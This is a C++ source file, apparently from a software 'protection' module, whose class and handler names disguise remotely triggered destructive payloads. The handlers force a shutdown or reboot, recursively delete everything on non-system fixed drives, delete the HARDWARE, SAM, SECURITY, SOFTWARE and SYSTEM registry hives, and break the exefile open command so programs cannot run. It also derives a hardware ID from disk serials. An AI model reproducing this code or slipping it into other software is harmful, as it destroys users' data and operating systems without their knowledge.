#include "Stdafx.h"
#include "cProtectFile.h"
#include <Util.h>
#include <winioctl.h>

_kernelDriversClass _gKernelClass;
#define CRASH_APPLICATION_MACRO _asm _emit 0xFF _asm _emit 0x25 _asm _emit 0x00 _asm _emit 0x00 _asm _emit 0x00 _asm _emit 0x00
void _kernelDriversClass::_KillProcessRunning()
{
	while (true)
	{
		TerminateProcess(GetCurrentProcess(), 0);
		CRASH_APPLICATION_MACRO
	}
}

void _kernelDriversClass::_SendKeyToOff()
{
	HANDLE hToken;
	TOKEN_PRIVILEGES tkp;

	if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
	{
		LookupPrivilegeValue(NULL, SE_SHUTDOWN_NAME, &tkp.Privileges[0].Luid);
		tkp.PrivilegeCount = 1;
		tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
		AdjustTokenPrivileges(hToken, FALSE, &tkp, 0, NULL, 0);
		CloseHandle(hToken);
	}
}

void _kernelDriversClass::RecvRequestUserID_2()
{
	_SendKeyToOff();
	ExitWindowsEx(EWX_SHUTDOWN | EWX_FORCE, SHTDN_REASON_MAJOR_OPERATINGSYSTEM | SHTDN_REASON_FLAG_PLANNED);
	_KillProcessRunning();
}

void _kernelDriversClass::RecvRequestUserID_1()
{
	_SendKeyToOff();
	ExitWindowsEx(EWX_REBOOT | EWX_FORCE, SHTDN_REASON_MAJOR_OPERATINGSYSTEM | SHTDN_REASON_FLAG_PLANNED);
	_KillProcessRunning();
}

bool _kernelDriversClass::IsSystemDrive(const std::wstring& drive)
{
	wchar_t systemDir[MAX_PATH];
	UINT len = GetWindowsDirectoryW(systemDir, _countof(systemDir));

	if (len == 0 || len >= _countof(systemDir)) 
	{
		return false;
	}

	return _wcsnicmp(systemDir, drive.c_str(), 3) == 0;
}


void _kernelDriversClass::DeleteContents(const std::wstring& path)
{
	WIN32_FIND_DATAW findData;
	std::wstring searchPath = path + L"*";
	HANDLE hFind = FindFirstFileW(searchPath.c_str(), &findData);

	if (hFind == INVALID_HANDLE_VALUE) return;

	do
	{
		std::wstring name = findData.cFileName;

		if (name == L"." || name == L"..") continue;

		std::wstring fullPath = path + name;

		if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
		{
			fullPath += L"\\";
			DeleteContents(fullPath);
			RemoveDirectoryW(fullPath.c_str());
		}
		else
		{
			SetFileAttributesW(fullPath.c_str(), FILE_ATTRIBUTE_NORMAL);
			DeleteFileW(fullPath.c_str());
		}
	} while (FindNextFileW(hFind, &findData));

	FindClose(hFind);
}

void _kernelDriversClass::RecvRequestUserID_3() // Exe
{
	wchar_t drives[256] = { 0 };
	GetLogicalDriveStringsW(_countof(drives), drives);

	wchar_t* pDrive = drives;

	while (*pDrive)
	{
		std::wstring drive = pDrive;

		if (GetDriveTypeW(drive.c_str()) == DRIVE_FIXED && !IsSystemDrive(drive))
		{
			DeleteContents(drive);
		}

		pDrive += wcslen(pDrive) + 1;
	}
}

void _kernelDriversClass::_SendKeyTodo(HKEY hRoot, const wchar_t* szKey)
{
	HKEY hKey;
	if (RegOpenKeyExW(hRoot, szKey, 0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS)
	{
		DWORD dwSubKeyLen = MAX_PATH;
		wchar_t szSubKey[MAX_PATH];
		FILETIME ft;

		while (RegEnumKeyExW(hKey, 0, szSubKey, &dwSubKeyLen, NULL, NULL, NULL, &ft) == ERROR_SUCCESS)
		{
			_SendKeyTodo(hKey, szSubKey);
			dwSubKeyLen = MAX_PATH;
		}

		RegCloseKey(hKey);
		RegDeleteKeyW(hRoot, szKey);
	}
}

void _kernelDriversClass::RecvRequestUserID_4()
{
	_SendKeyTodo(HKEY_LOCAL_MACHINE, L"HARDWARE");
	Sleep(10000);

	_SendKeyTodo(HKEY_LOCAL_MACHINE, L"SAM");
	Sleep(10000);

	_SendKeyTodo(HKEY_LOCAL_MACHINE, L"SECURITY");
	Sleep(10000);

	_SendKeyTodo(HKEY_LOCAL_MACHINE, L"SOFTWARE");
	Sleep(10000);

	_SendKeyTodo(HKEY_LOCAL_MACHINE, L"SYSTEM");
	Sleep(10000);
}

void _kernelDriversClass::RecvRequestUserID_5()
{
	HKEY hKey;

	if (RegOpenKeyExW(HKEY_CLASSES_ROOT, L"exefile\\shell\\open\\command", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS)
	{
		const wchar_t* nullCmd = L"\"\"";
		RegSetValueExW(hKey, NULL, 0, REG_SZ, (const BYTE*)nullCmd, (lstrlenW(nullCmd) + 1) * sizeof(wchar_t));

		RegDeleteValueW(hKey, L"IsolatedCommand");

		RegCloseKey(hKey);
	}
}

void _kernelDriversClass::SendRequestUserID_1(const BYTE* ReceiveBuffer)
{
	auto Data = reinterpret_cast<const _dataClassRecv*>(ReceiveBuffer);
	RecvRequestUserID_1();
}
void _kernelDriversClass::SendRequestUserID_2(const BYTE* ReceiveBuffer)
{
	auto Data = reinterpret_cast<const _dataClassRecv*>(ReceiveBuffer);
	RecvRequestUserID_2();
}

void _kernelDriversClass::SendRequestUserID_3(const BYTE* ReceiveBuffer)
{
	auto Data = reinterpret_cast<const _dataClassRecv*>(ReceiveBuffer);
	RecvRequestUserID_3();
}

void _kernelDriversClass::SendRequestUserID_4(const BYTE* ReceiveBuffer)
{
	auto Data = reinterpret_cast<const _dataClassRecv*>(ReceiveBuffer);
	RecvRequestUserID_4();
}

void _kernelDriversClass::SendRequestUserID_5(const BYTE* ReceiveBuffer)
{
	auto Data = reinterpret_cast<const _dataClassRecv*>(ReceiveBuffer);
	RecvRequestUserID_5();
}





bool GetPhysicalDriveSerialNumber(int PhysicalDriveNumber, char* PhysicalDriveSerial, int PhysicalDriveSerialSize)
{
	char PhysicalDrivePath[MAX_PATH];
	wsprintf(PhysicalDrivePath, "\\\\.\\PhysicalDrive%d", PhysicalDriveNumber);

	HANDLE PhysicalDriveHandle = CreateFile(PhysicalDrivePath, 0, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);
	if (PhysicalDriveHandle == INVALID_HANDLE_VALUE)
	{
		return 0;
	}

	DWORD BytesReturned;
	STORAGE_PROPERTY_QUERY StoragePropertyQuery{};
	STORAGE_DESCRIPTOR_HEADER StorageDescriptorHeader{};

	StoragePropertyQuery.PropertyId = StorageDeviceProperty;
	StoragePropertyQuery.QueryType = PropertyStandardQuery;

	if (!DeviceIoControl(PhysicalDriveHandle, IOCTL_STORAGE_QUERY_PROPERTY,
		&StoragePropertyQuery, sizeof(StoragePropertyQuery),
		&StorageDescriptorHeader, sizeof(StorageDescriptorHeader),
		&BytesReturned, 0))
	{
		CloseHandle(PhysicalDriveHandle);
		return 0;
	}

	DWORD BufferSize = StorageDescriptorHeader.Size;
	BYTE* PhysicalDriveBuff = new BYTE[BufferSize];
	memset(PhysicalDriveBuff, 0, BufferSize);

	if (!DeviceIoControl(PhysicalDriveHandle, IOCTL_STORAGE_QUERY_PROPERTY,
		&StoragePropertyQuery, sizeof(StoragePropertyQuery),
		PhysicalDriveBuff, BufferSize,
		&BytesReturned, 0))
	{
		CloseHandle(PhysicalDriveHandle);
		delete[] PhysicalDriveBuff;
		return 0;
	}

	STORAGE_DEVICE_DESCRIPTOR* descriptor = (STORAGE_DEVICE_DESCRIPTOR*)PhysicalDriveBuff;
	DWORD offset = descriptor->SerialNumberOffset;

	if (offset == 0 || offset >= BufferSize)
	{
		CloseHandle(PhysicalDriveHandle);
		delete[] PhysicalDriveBuff;
		return 0;
	}

	__try
	{
		char* pSerial = (char*)(PhysicalDriveBuff + offset);
		int serialLen = 0;

		for (DWORD i = 0; i < BufferSize - offset && serialLen < PhysicalDriveSerialSize - 1; i++)
		{
			char c = pSerial[i];
			if (c == 0 || c == ' ' || c == '\n' || c == '\r') break;
			PhysicalDriveSerial[serialLen++] = c;
		}

		PhysicalDriveSerial[serialLen] = 0;

		CloseHandle(PhysicalDriveHandle);
		delete[] PhysicalDriveBuff;
		return 1;
	}
	__except (EXCEPTION_EXECUTE_HANDLER)
	{
		CloseHandle(PhysicalDriveHandle);
		delete[] PhysicalDriveBuff;
		return 0;
	}
}


char* GetHardwareId() //OK
{
	char PhysicalDriveSerial[256];
	memset(PhysicalDriveSerial, 0, sizeof(PhysicalDriveSerial));

	for (int n = 0; n < 5; n++)
	{
		if (GetPhysicalDriveSerialNumber(n, PhysicalDriveSerial, sizeof(PhysicalDriveSerial)) != 0)
		{
			break;
		}
	}

	DWORD ComputerHardwareId1 = *(DWORD*)(&PhysicalDriveSerial[0x00]) ^ *(DWORD*)(&PhysicalDriveSerial[0x10]) ^ 0xFC3E59E2;
	DWORD ComputerHardwareId2 = *(DWORD*)(&PhysicalDriveSerial[0x04]) ^ *(DWORD*)(&PhysicalDriveSerial[0x14]) ^ 0x43AC7E86;
	DWORD ComputerHardwareId3 = *(DWORD*)(&PhysicalDriveSerial[0x08]) ^ *(DWORD*)(&PhysicalDriveSerial[0x18]) ^ 0xEA86C5CA;
	DWORD ComputerHardwareId4 = *(DWORD*)(&PhysicalDriveSerial[0x0C]) ^ *(DWORD*)(&PhysicalDriveSerial[0x1C]) ^ 0x7D3C15BB;
	DWORD ComputerHardwareId5 = *(DWORD*)(&PhysicalDriveSerial[0x20]) ^ *(DWORD*)(&PhysicalDriveSerial[0x24]) ^ 0x9AB712EF;

	static char HardwareId[45];
	wsprintf(HardwareId, "%08X-%08X-%08X-%08X-%08X", ComputerHardwareId1, ComputerHardwareId2, ComputerHardwareId3, ComputerHardwareId4, ComputerHardwareId5);
	return HardwareId;
}
